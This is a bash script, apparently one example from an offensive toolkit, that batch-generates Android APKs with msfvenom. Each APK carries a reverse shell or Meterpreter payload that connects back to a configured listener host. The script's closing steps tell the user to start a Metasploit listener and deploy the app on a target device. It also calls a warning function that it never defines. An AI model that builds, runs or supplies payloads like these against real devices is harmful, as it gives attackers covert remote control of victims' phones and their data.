#!/bin/bash
################################################################################
# Example 4: Batch Payload Generation
#
# This example shows how to generate multiple payloads automatically
# Useful for creating different payload variants
################################################################################

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
RESET='\033[0m'

print_info() { echo -e "${BLUE}[*]${RESET} $1"; }
print_success() { echo -e "${GREEN}[✓]${RESET} $1"; }
print_error() { echo -e "${RED}[✗]${RESET} $1"; }

# ============================================================================
# CONFIGURATION
# ============================================================================

# Base configuration
LHOST="192.168.1.100"
BASE_LPORT="4444"

# Output directory
OUTPUT_DIR="../output"

# Payloads to generate (name:payload:port)
declare -a PAYLOADS=(
    "tcp_shell:android/shell/reverse_tcp:4444"
    "http_shell:android/shell/reverse_http:4445"
    "tcp_meterpreter:android/meterpreter/reverse_tcp:4446"
    "http_meterpreter:android/meterpreter/reverse_http:4447"
    "https_meterpreter:android/meterpreter/reverse_https:4448"
)

# ============================================================================
# FUNCTIONS
# ============================================================================

generate_single_payload() {
    local name=$1
    local payload=$2
    local port=$3

    print_info "Generating: $name"
    print_info "  Payload: $payload"
    print_info "  Port: $port"

    if msfvenom -p "$payload" \
        LHOST="$LHOST" \
        LPORT="$port" \
        -a dalvik \
        --platform android \
        -o "$OUTPUT_DIR/${name}.apk" 2>&1 | grep -v "Created" | grep -v "^$"; then

        print_success "$name generated"
        echo "    File: $OUTPUT_DIR/${name}.apk"
        echo "    Size: $(du -h "$OUTPUT_DIR/${name}.apk" | cut -f1)"
        echo ""
        return 0
    else
        print_error "Failed to generate $name"
        return 1
    fi
}

# ============================================================================
# MAIN
# ============================================================================

main() {
    clear

    echo -e "${BLUE}"
    echo "╔════════════════════════════════════════════════════════════╗"
    echo "║  EXAMPLE 4: Batch Payload Generation                      ║"
    echo "╚════════════════════════════════════════════════════════════╝"
    echo -e "${RESET}"

    # Check dependencies
    if ! command -v msfvenom &> /dev/null; then
        print_error "msfvenom not found"
        exit 1
    fi

    # Create output directory
    mkdir -p "$OUTPUT_DIR"

    # Display configuration
    echo ""
    echo "Configuration:"
    echo "  LHOST: $LHOST"
    echo "  Output: $OUTPUT_DIR"
    echo "  Payloads to generate: ${#PAYLOADS[@]}"
    echo ""

    # List payloads
    echo "Payloads:"
    for i in "${!PAYLOADS[@]}"; do
        IFS=':' read -r name payload port <<< "${PAYLOADS[$i]}"
        echo "  $((i+1)). $name ($payload on port $port)"
    done
    echo ""

    # Confirmation
    read -p "Generate all payloads? (y/N) " -n 1 -r
    echo
    [[ ! $REPLY =~ ^[Yy]$ ]] && exit 0

    echo ""
    print_info "Starting batch generation..."
    echo ""

    local success=0
    local failed=0

    # Generate each payload
    for payload_config in "${PAYLOADS[@]}"; do
        IFS=':' read -r name payload port <<< "$payload_config"

        if generate_single_payload "$name" "$payload" "$port"; then
            ((success++))
        else
            ((failed++))
        fi
    done

    # Summary
    echo ""
    echo "════════════════════════════════════════════════════════════"
    echo "Batch Generation Summary:"
    echo "  Generated: $success"
    echo "  Failed: $failed"
    echo "  Total: $((success + failed))"
    echo "════════════════════════════════════════════════════════════"
    echo ""

    # List generated files
    echo "Generated Files:"
    ls -lh "$OUTPUT_DIR"/*.apk 2>/dev/null | awk '{print "  " $9 " (" $5 ")"}' || echo "  No files found"
    echo ""

    # Next steps
    echo "Next steps:"
    echo "  1. Choose which payload to use"
    echo "  2. Set up corresponding Metasploit listener"
    echo "  3. Deploy on target device"
    echo ""

    if [ $failed -eq 0 ]; then
        print_success "All payloads generated successfully!"
    else
        print_warn "$failed payload(s) failed to generate"
    fi

    echo ""
}

main "$@"
